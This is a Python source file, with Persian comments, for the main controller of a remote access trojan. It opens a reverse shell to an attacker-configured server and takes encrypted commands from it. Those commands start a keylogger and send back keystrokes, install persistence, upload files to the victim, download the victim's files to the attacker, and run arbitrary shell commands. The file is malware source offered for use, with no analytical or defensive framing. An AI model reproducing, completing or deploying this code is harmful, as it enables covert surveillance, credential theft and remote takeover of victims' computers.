import json
import threading
import time
import os
import sys

from core.reverse_shell import ReverseShell
from core.keylogger import Keylogger
from core.file_manager import FileManager
from core.persistence import Persistence

class Trojan:
    def __init__(self):
        # بارگذاری تنظیمات
        with open('config/settings.json', 'r') as f:
            self.config = json.load(f)
        
        self.shell = None
        self.keylogger = Keylogger()
        self.file_manager = None
        self.persistence = Persistence()
        self.running = True
        
    def start(self):
        """شروع تروجان"""
        print("[+] Trojan started")
        
        # اتصال به سرور
        self.shell = ReverseShell(
            self.config['SERVER_IP'], 
            self.config['SERVER_PORT']
        )
        
        if not self.shell.connect():
            print("[-] Failed to connect, retrying in 30 seconds...")
            time.sleep(30)
            self.start()  # تلاش مجدد
            return
        
        # ایجاد FileManager با سوکت
        self.file_manager = FileManager(self.shell.socket)
        
        # شروع حلقه اصلی
        self.command_loop()
    
    def command_loop(self):
        """حلقه دریافت و پردازش دستورات"""
        while self.running:
            try:
                # دریافت فرمان از سرور
                encrypted_cmd = self.shell.socket.recv(4096)
                if not encrypted_cmd:
                    break
                
                from utils.encrypt import decrypt_message
                command = decrypt_message(encrypted_cmd)
                print(f"[+] Command: {command}")
                
                # پردازش فرمان‌های ویژه
                if command == 'keylog_start':
                    self.keylogger.start()
                    response = "[+] Keylogger started"
                
                elif command == 'keylog_stop':
                    self.keylogger.stop()
                    response = "[+] Keylogger stopped"
                
                elif command == 'keylog_get':
                    logs = self.keylogger.get_logs()
                    response = f"Keylogs:\n{logs}" if logs else "[+] No keylogs yet"
                
                elif command == 'persist':
                    response = self.persistence.make_persistent()
                
                elif command.startswith('upload '):
                    filename = command[7:].strip()
                    response = self.handle_upload(filename)
                
                elif command.startswith('download '):
                    filename = command[9:].strip()
                    response = self.handle_download(filename)
                
                else:
                    # فرمان عادی - اجرا توسط reverse shell
                    response = self.shell.execute_command(command)
                
                # ارسال پاسخ
                from utils.encrypt import encrypt_message
                encrypted_response = encrypt_message(response)
                self.shell.socket.send(encrypted_response)
                
            except Exception as e:
                print(f"[-] Error in command loop: {e}")
                break
        
        self.cleanup()
    
    def handle_upload(self, filename):
        """دریافت فایل از مهاجم و ذخیره در سیستم قربانی"""
        try:
            # دریافت سایز فایل
            size_data = self.shell.socket.recv(1024)
            file_size = int(size_data.decode())
            
            # دریافت داده‌های فایل
            received = 0
            file_data = b''
            while received < file_size:
                chunk = self.shell.socket.recv(4096)
                if not chunk:
                    break
                file_data += chunk
                received += len(chunk)
            
            # ذخیره فایل
            with open(filename, 'wb') as f:
                f.write(file_data)
            
            return f"[+] File uploaded successfully: {filename}"
            
        except Exception as e:
            return f"[-] Upload failed: {e}"
    
    def handle_download(self, filename):
        """ارسال فایل به مهاجم"""
        try:
            if not os.path.exists(filename):
                return f"[-] File not found: {filename}"
            
            # خوندن فایل
            with open(filename, 'rb') as f:
                file_data = f.read()
            
            # ارسال سایز فایل
            self.shell.socket.send(str(len(file_data)).encode())
            
            # ارسال داده‌های فایل
            self.shell.socket.send(file_data)
            
            return f"[+] File sent: {filename}"
            
        except Exception as e:
            return f"[-] Download failed: {e}"
    
    def cleanup(self):
        """پاک‌سازی و بستن اتصالات"""
        self.running = False
        if self.keylogger:
            self.keylogger.stop()
        if self.shell:
            self.shell.socket.close()
        print("[+] Trojan stopped")

if __name__ == "__main__":
    trojan = Trojan()
    trojan.start()
    